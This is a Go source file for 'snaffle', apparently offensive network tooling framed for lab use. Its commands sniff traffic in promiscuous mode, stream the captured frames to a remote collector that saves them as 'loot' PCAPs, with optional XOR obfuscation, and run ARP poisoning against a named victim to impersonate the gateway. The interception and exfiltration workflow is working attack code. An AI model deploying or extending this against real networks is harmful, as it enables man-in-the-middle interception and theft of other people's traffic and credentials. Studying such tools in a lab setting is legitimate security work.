// snaffle captures lab traffic, collects PCAPs, and performs restorable ARP poisoning.
package main

import (
	"context"
	"crypto/tls"
	"errors"
	"flag"
	"fmt"
	"log"
	"math"
	"net"
	"os"
	"os/signal"
	"strings"
	"syscall"
	"time"

	"snaffle/internal/arp"
	"snaffle/internal/capture"
	"snaffle/internal/collector"
	"snaffle/internal/inspect"
	"snaffle/internal/pcapfile"
	"snaffle/internal/protocol"
	"snaffle/internal/transport"

	"github.com/gopacket/gopacket/pcap"
)

var version = "dev"

func main() {
	log.SetFlags(log.Ltime | log.Lmicroseconds)
	ctx, stop := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer stop()
	if err := run(ctx, os.Args[1:]); err != nil {
		if errors.Is(err, flag.ErrHelp) {
			return
		}
		log.Printf("[-] %v", err)
		os.Exit(1)
	}
}

func run(ctx context.Context, args []string) error {
	if len(args) == 0 {
		usage()
		return errors.New("a command is required")
	}
	switch args[0] {
	case "sniff":
		return runSniff(ctx, args[1:])
	case "collect":
		return runCollect(ctx, args[1:])
	case "arp":
		return runARP(ctx, args[1:])
	case "ifaces":
		return listIfaces(args[1:])
	case "version", "--version", "-version":
		fmt.Println("snaffle", version)
		return nil
	case "help", "-h", "--help":
		usage()
		return nil
	default:
		usage()
		return fmt.Errorf("unknown command %q", args[0])
	}
}

func usage() {
	fmt.Fprintln(os.Stderr, `snaffle - lab packet capture, collection, and ARP interception

  snaffle sniff  -i eth0 [-w local.pcap] [-a collector:4444] [options]
  snaffle collect -l :4444 -o loot [options]
  snaffle arp    -i eth0 -t victim-ip -g gateway-ip [options]
  snaffle ifaces
  snaffle version

Use "snaffle <command> -h" for command options. See README.md and LAB_GUIDE.md.`)
}

func mustRoot() {
	if os.Geteuid() != 0 {
		log.Printf("[!] not root: capture requires CAP_NET_RAW (and suitable libpcap permissions)")
	}
}

type terminalError struct{ err error }

func (e *terminalError) Error() string { return e.err.Error() }
func (e *terminalError) Unwrap() error { return e.err }

func terminal(err error) error { return &terminalError{err: err} }

type sniffOptions struct {
	iface         string
	collector     string
	filter        string
	snapLen       int
	localPCAP     string
	xorKey        []byte
	retry         time.Duration
	heartbeat     time.Duration
	dialTimeout   time.Duration
	writeTimeout  time.Duration
	maxLocalBytes int64
	promisc       bool
	tlsConfig     *tls.Config
}

func runSniff(ctx context.Context, args []string) error {
	flags := flag.NewFlagSet("sniff", flag.ContinueOnError)
	iface := flags.String("i", "", "capture interface (default: first non-loopback IPv4 device)")
	collectorAddress := flags.String("a", "", "collector host:port (enables streaming)")
	filter := flags.String("f", "", "BPF filter, for example 'tcp port 80'")
	snapLen := flags.Int("s", int(capture.DefaultSnapLen), "snapshot length in bytes")
	localPCAP := flags.String("w", "", "also write frames to this local PCAP")
	key := flags.String("k", "", "XOR payload-obfuscation key (not encryption)")
	retry := flags.Duration("retry", 3*time.Second, "delay between failed capture sessions")
	heartbeat := flags.Duration("heartbeat", 30*time.Second, "collector heartbeat interval")
	dialTimeout := flags.Duration("dial-timeout", 5*time.Second, "collector connect/TLS handshake timeout")
	writeTimeout := flags.Duration("write-timeout", 15*time.Second, "collector write deadline")
	maxLocalMiB := flags.Int64("max-local-mib", 0, "local PCAP size limit in MiB (0 = unlimited)")
	promisc := flags.Bool("promisc", true, "enable promiscuous capture")
	useTLS := flags.Bool("tls", false, "use TLS with system trust roots")
	caFile := flags.String("tls-ca", "", "CA certificate used to authenticate the collector")
	serverName := flags.String("tls-server-name", "", "TLS server name (default: collector host)")
	certFile := flags.String("tls-cert", "", "client certificate for mutual TLS")
	keyFile := flags.String("tls-key", "", "client private key for mutual TLS")
	insecure := flags.Bool("tls-insecure", false, "disable TLS certificate verification (disposable labs only)")
	if err := flags.Parse(args); err != nil {
		return err
	}
	if flags.NArg() != 0 {
		return fmt.Errorf("unexpected arguments: %v", flags.Args())
	}
	if *collectorAddress == "" && *localPCAP == "" {
		return errors.New("sniff requires -a collector:port and/or -w local.pcap")
	}
	if *snapLen < 1 || *snapLen > math.MaxInt32 || int32(*snapLen) > capture.MaxSnapLen {
		return fmt.Errorf("snaplen must be between 1 and %d", capture.MaxSnapLen)
	}
	if *collectorAddress != "" && *snapLen > protocol.MaxPayloadSize-1024 {
		return fmt.Errorf("snaplen %d leaves insufficient room in a collector message; maximum %d", *snapLen, protocol.MaxPayloadSize-1024)
	}
	if *retry <= 0 || *heartbeat <= 0 || *dialTimeout <= 0 || *writeTimeout <= 0 {
		return errors.New("retry, heartbeat, dial, and write durations must be greater than zero")
	}
	if *maxLocalMiB < 0 || *maxLocalMiB > math.MaxInt64/(1<<20) {
		return errors.New("invalid local PCAP size limit")
	}

	options := sniffOptions{
		iface: *iface, collector: *collectorAddress, filter: *filter, snapLen: *snapLen,
		localPCAP: *localPCAP, xorKey: []byte(*key), retry: *retry, heartbeat: *heartbeat,
		dialTimeout: *dialTimeout, writeTimeout: *writeTimeout,
		maxLocalBytes: *maxLocalMiB << 20, promisc: *promisc,
	}
	if *collectorAddress == "" {
		if *useTLS || *caFile != "" || *certFile != "" || *keyFile != "" || *insecure {
			return errors.New("TLS options require -a collector:port")
		}
	} else {
		host, _, err := net.SplitHostPort(*collectorAddress)
		if err != nil {
			return fmt.Errorf("invalid collector address: %w", err)
		}
		tlsEnabled := *useTLS || *caFile != "" || *certFile != "" || *keyFile != "" || *insecure
		if tlsEnabled {
			name := *serverName
			if name == "" {
				name = host
			}
			config, err := transport.ClientConfig(*caFile, name, *certFile, *keyFile, *insecure)
			if err != nil {
				return err
			}
			options.tlsConfig = config
			if *insecure {
				log.Printf("[!] TLS certificate verification is disabled")
			}
		}
	}

	effectiveFilter, err := capture.ExcludeCollector(options.filter, options.collector, nil)
	if err != nil {
		return fmt.Errorf("build safe collector exclusion filter: %w", err)
	}
	log.Printf("[*] BPF filter: %q", effectiveFilter)
	mustRoot()
	for {
		err := sniffOnce(ctx, options, effectiveFilter)
		if err == nil || ctx.Err() != nil {
			return nil
		}
		var terminalErr *terminalError
		if errors.Is(err, pcapfile.ErrCaptureLimit) || errors.As(err, &terminalErr) {
			return err
		}
		log.Printf("[-] capture session ended: %v; retrying in %s", err, options.retry)
		timer := time.NewTimer(options.retry)
		select {
		case <-ctx.Done():
			timer.Stop()
			return nil
		case <-timer.C:
		}
	}
}

func sniffOnce(ctx context.Context, options sniffOptions, filter string) (returnErr error) {
	live, err := capture.Open(capture.Options{Interface: options.iface, Filter: filter, SnapLen: int32(options.snapLen), Promisc: options.promisc})
	if err != nil {
		return err
	}
	defer live.Close()
	log.Printf("[*] capturing on %s", live.Interface())

	var conn net.Conn
	var codec *protocol.Codec
	sequence := uint64(1)
	if options.collector != "" {
		conn, err = transport.DialContext(ctx, options.collector, options.tlsConfig, options.dialTimeout)
		if err != nil {
			return fmt.Errorf("connect collector: %w", err)
		}
		defer conn.Close()
		codec = protocol.New(conn, conn, options.xorKey)
		writeMessage := func(msg *protocol.Message) error {
			msg.Version = protocol.Version
			msg.Sequence = sequence
			if err := conn.SetWriteDeadline(time.Now().Add(options.writeTimeout)); err != nil {
				return err
			}
			if err := codec.WriteMessage(msg); err != nil {
				return err
			}
			sequence++
			return nil
		}
		if err := writeMessage(&protocol.Message{Type: protocol.TypeHello,
			Hello: &protocol.Hello{Host: hostName(), Iface: live.Interface(), LinkType: uint32(live.LinkType())}}); err != nil {
			return fmt.Errorf("send HELLO: %w", err)
		}
		defer func() {
			if ctx.Err() == nil {
				return
			}
			_ = writeMessage(&protocol.Message{Type: protocol.TypeClose})
			_ = conn.SetReadDeadline(time.Now().Add(time.Second))
			_, _ = codec.ReadMessage()
		}()
		if options.tlsConfig != nil {
			log.Printf("[+] streaming to %s using TLS", options.collector)
		} else {
			log.Printf("[+] streaming to %s using plain TCP", options.collector)
		}
	}

	var local *pcapfile.Writer
	if options.localPCAP != "" {
		local, err = pcapfile.CreateLocal(options.localPCAP, uint32(options.snapLen), live.LinkType(), options.maxLocalBytes)
		if err != nil {
			return terminal(fmt.Errorf("create local PCAP: %w", err))
		}
		defer func() {
			if err := local.Close(); err != nil && returnErr == nil {
				returnErr = terminal(err)
			}
		}()
		log.Printf("[*] writing local PCAP: %s", local.Path())
	}

	sendMessage := func(msg *protocol.Message) error {
		if codec == nil {
			return nil
		}
		msg.Version = protocol.Version
		msg.Sequence = sequence
		if err := conn.SetWriteDeadline(time.Now().Add(options.writeTimeout)); err != nil {
			return err
		}
		if err := codec.WriteMessage(msg); err != nil {
			return err
		}
		sequence++
		return nil
	}
	heartbeat := time.NewTicker(options.heartbeat)
	defer heartbeat.Stop()
	serviceHeartbeat := func() error {
		select {
		case <-heartbeat.C:
			if err := sendMessage(&protocol.Message{Type: protocol.TypeHeartbeat}); err != nil {
				return fmt.Errorf("send heartbeat: %w", err)
			}
		default:
		}
		return nil
	}

	for {
		if ctx.Err() != nil {
			return nil
		}
		if err := serviceHeartbeat(); err != nil {
			return err
		}
		frame, err := live.Next()
		if errors.Is(err, capture.ErrReadTimeout) {
			continue
		}
		if err != nil {
			if ctx.Err() != nil {
				return nil
			}
			return err
		}
		if len(frame.Data) == 0 {
			continue
		}
		ci := pcapfile.NewCaptureInfo(frame.CaptureInfo.Timestamp, len(frame.Data), int64(frame.CaptureInfo.Length))
		if local != nil {
			if err := local.WritePacket(ci, frame.Data); err != nil {
				return terminal(fmt.Errorf("write local PCAP: %w", err))
			}
		}
		if codec != nil {
			if err := sendMessage(&protocol.Message{Type: protocol.TypeFrame,
				Frame: &protocol.Frame{UnixNano: ci.Timestamp.UnixNano(), OrigLen: int64(ci.Length)}, Payload: frame.Data}); err != nil {
				return fmt.Errorf("send frame: %w", err)
			}
		}
	}
}

func runCollect(ctx context.Context, args []string) error {
	flags := flag.NewFlagSet("collect", flag.ContinueOnError)
	listenAddress := flags.String("l", ":4444", "listen host:port")
	outputDir := flags.String("o", "loot", "PCAP output directory")
	key := flags.String("k", "", "XOR payload-obfuscation key (must match sniffer)")
	maxConnections := flags.Int("max-conns", collector.DefaultMaxConnections, "maximum concurrent capture sessions")
	readTimeout := flags.Duration("read-timeout", collector.DefaultReadTimeout, "per-message read deadline")
	writeTimeout := flags.Duration("write-timeout", collector.DefaultWriteTimeout, "control-message write deadline")
	maxCaptureMiB := flags.Int64("max-capture-mib", collector.DefaultMaxCaptureBytes/(1<<20), "maximum PCAP bytes per session")
	maxFlows := flags.Int("max-flows", 1024, "maximum TCP flows per capture session")
	maxFlowKiB := flags.Int("max-flow-kib", 4096, "maximum buffered application KiB per flow")
	maxBufferMiB := flags.Int("max-buffer-mib", inspect.DefaultMaxTotalBytes/(1<<20), "maximum total inspection buffer MiB per session")
	maxStreamKiB := flags.Int("max-stream-kib", 256, "maximum buffered KiB per TCP direction")
	flowIdle := flags.Duration("flow-idle", 2*time.Minute, "TCP flow idle expiration")
	maxEvents := flags.Int("max-events", 32, "maximum inspection events per frame")
	certFile := flags.String("tls-cert", "", "TLS server certificate")
	keyFile := flags.String("tls-key", "", "TLS server private key")
	clientCA := flags.String("tls-client-ca", "", "require client certificates signed by this CA")
	if err := flags.Parse(args); err != nil {
		return err
	}
	if flags.NArg() != 0 {
		return fmt.Errorf("unexpected arguments: %v", flags.Args())
	}
	if *readTimeout <= 0 || *writeTimeout <= 0 || *flowIdle <= 0 {
		return errors.New("read, write, and flow-idle durations must be greater than zero")
	}
	if *maxFlows <= 0 || *maxFlows > 1_000_000 || *maxFlowKiB <= 0 || *maxFlowKiB > 1<<20 ||
		*maxBufferMiB <= 0 || *maxBufferMiB > 1024 ||
		*maxStreamKiB <= 0 || *maxStreamKiB > 1<<20 || *maxEvents <= 0 || *maxEvents > 1_000_000 {
		return errors.New("flow, stream, and event limits are outside their supported ranges")
	}
	if *maxCaptureMiB < 1 || *maxCaptureMiB > math.MaxInt64/(1<<20) {
		return errors.New("max-capture-mib must be a positive, representable size")
	}
	var tlsConfig *tls.Config
	var err error
	if *certFile != "" || *keyFile != "" || *clientCA != "" {
		tlsConfig, err = transport.ServerConfig(*certFile, *keyFile, *clientCA)
		if err != nil {
			return err
		}
	}
	listener, err := net.Listen("tcp", *listenAddress)
	if err != nil {
		return fmt.Errorf("listen: %w", err)
	}
	if tlsConfig != nil {
		listener = tls.NewListener(listener, tlsConfig)
	}
	server, err := collector.New(collector.Config{
		OutputDir: *outputDir, MaxConnections: *maxConnections,
		ReadTimeout: *readTimeout, WriteTimeout: *writeTimeout, MaxCaptureBytes: *maxCaptureMiB << 20,
		Inspection: inspect.Options{FlowIdleTimeout: *flowIdle, MaxFlows: *maxFlows,
			MaxFlowBytes: *maxFlowKiB << 10, MaxTotalBytes: *maxBufferMiB << 20,
			MaxStreamBuffer: *maxStreamKiB << 10, MaxEventsPerFrame: *maxEvents},
		Logger: log.Default(),
	}, []byte(*key))
	if err != nil {
		listener.Close()
		return err
	}
	security := "plain TCP"
	if tlsConfig != nil {
		security = "TLS"
		if *clientCA != "" {
			security = "mutual TLS"
		}
	}
	log.Printf("[+] collector listening on %s (%s), PCAPs -> %s/", listener.Addr(), security, *outputDir)
	return server.Serve(ctx, listener)
}

func runARP(ctx context.Context, args []string) error {
	flags := flag.NewFlagSet("arp", flag.ContinueOnError)
	iface := flags.String("i", "", "Ethernet interface (default: interface containing both targets)")
	victim := flags.String("t", "", "victim IPv4 address")
	gateway := flags.String("g", "", "gateway/server IPv4 address to impersonate")
	period := flags.Duration("p", arp.DefaultInterval, "poison interval")
	restoreAttempts := flags.Int("restore-attempts", arp.DefaultRestoreAttempts, "restoration rounds on shutdown/error")
	restoreInterval := flags.Duration("restore-interval", arp.DefaultRestoreInterval, "delay between restoration rounds")
	if err := flags.Parse(args); err != nil {
		return err
	}
	if flags.NArg() != 0 {
		return fmt.Errorf("unexpected arguments: %v", flags.Args())
	}
	if *victim == "" || *gateway == "" {
		return errors.New("arp requires -t victim-ip and -g gateway-ip")
	}
	if *period <= 0 || *restoreAttempts < 1 || *restoreInterval < 0 {
		return errors.New("poison interval and restoration attempts must be positive; restoration delay cannot be negative")
	}
	config := arp.Config{Interface: *iface, Victim: net.ParseIP(*victim), Gateway: net.ParseIP(*gateway),
		Interval: *period, RestoreAttempts: *restoreAttempts, RestoreInterval: *restoreInterval}
	if err := arp.ValidateConfig(config); err != nil {
		return err
	}
	mustRoot()
	return arp.Run(ctx, config, log.Default())
}

func listIfaces(args []string) error {
	if len(args) != 0 {
		return errors.New("ifaces takes no arguments")
	}
	devices, err := pcap.FindAllDevs()
	if err != nil {
		return err
	}
	for _, device := range devices {
		addresses := make([]string, 0, len(device.Addresses))
		for _, address := range device.Addresses {
			if address.IP != nil {
				addresses = append(addresses, address.IP.String())
			}
		}
		fmt.Printf("%-16s %s\n", device.Name, strings.Join(addresses, ", "))
	}
	return nil
}

func hostName() string {
	host, err := os.Hostname()
	if err != nil {
		return "unknown"
	}
	return host
}
